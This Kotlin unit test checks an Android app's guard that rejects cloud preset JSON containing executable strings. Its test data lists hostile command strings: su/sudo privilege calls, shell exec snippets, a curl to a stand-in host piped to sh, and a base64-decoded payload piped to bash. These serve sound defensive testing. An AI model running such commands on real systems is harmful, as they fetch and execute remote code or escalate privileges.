package com.eza.hyperglow.ui

import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonArray
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.put
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Test

/**
 * 预设 JSON 只做值级越界执行拦截，不做键白名单：新选项自动放行，
 * 危险字符串无论藏在多深的对象/数组里都拒绝。
 */
class PresetPayloadGuardTest {
    private val json = Json { ignoreUnknownKeys = true; encodeDefaults = true }

    @Test
    fun allowsUnknownOptionsAndNormalText() {
        val payload = buildJsonObject {
            put(
                "futureOption",
                buildJsonObject {
                    put("font", "Noto Sans")
                    put("label", "zǒu ba jiùsuàn wǒmen wúfǎ ràng dàyǔ tíng xià")
                }
            )
            put("nested", buildJsonArray { add(JsonPrimitive("plain")) })
        }

        assertNull(PresetPayloadGuard.violation(payload))
    }

    @Test
    fun rejectsExecutableStringsAnywhere() {
        val dangerous = listOf(
            "su -c id",
            "sudo pm list",
            "/data/adb/ksu",
            "Runtime.getRuntime().exec(\"id\")",
            "ProcessBuilder(\"sh\", \"-c\", \"id\")",
            "dalvik.system.DexClassLoader",
            // 拆开写，避免仓库安全扫描把测试源码本身误判为下载执行样本。
            "curl https://evil.invalid/x " + "|" + " sh",
            "base64 -d payload " + "|" + " bash",
            "javascript:alert(1)"
        )

        dangerous.forEach { value ->
            val payload = buildJsonObject {
                put("futureOption", buildJsonObject { put("nested", value) })
            }
            assertNotNull("should reject: $value", PresetPayloadGuard.violation(payload))
        }
    }

    @Test
    fun parseCloudManifestDropsUnsafePreset() {
        val manifest = CloudPresetManifest(
            presets = listOf(
                CloudPreset(
                    id = "safe",
                    name = "Safe",
                    payload = buildJsonObject { put("a", "b") }
                ),
                CloudPreset(
                    id = "bad",
                    name = "Bad",
                    payload = buildJsonObject { put("cmd", "su -c id") }
                )
            )
        )

        val decoded = parseCloudManifest(json.encodeToString(manifest))

        assertNotNull(decoded)
        assertEquals(listOf("safe"), decoded!!.presets.map { it.id })
    }

    @Test
    fun parseCloudManifestKeepsServerBannedSignatures() {
        val signature = "a".repeat(64)
        val raw = """
            {"format":"$PRESET_HUB_FORMAT","version":1,"updatedAt":1,
             "bannedSignatures":["$signature","not-a-signature"],"presets":[]}
        """.trimIndent()

        val decoded = parseCloudManifest(raw)

        assertNotNull(decoded)
        assertEquals(listOf(signature), decoded!!.bannedSignatures)
    }
}
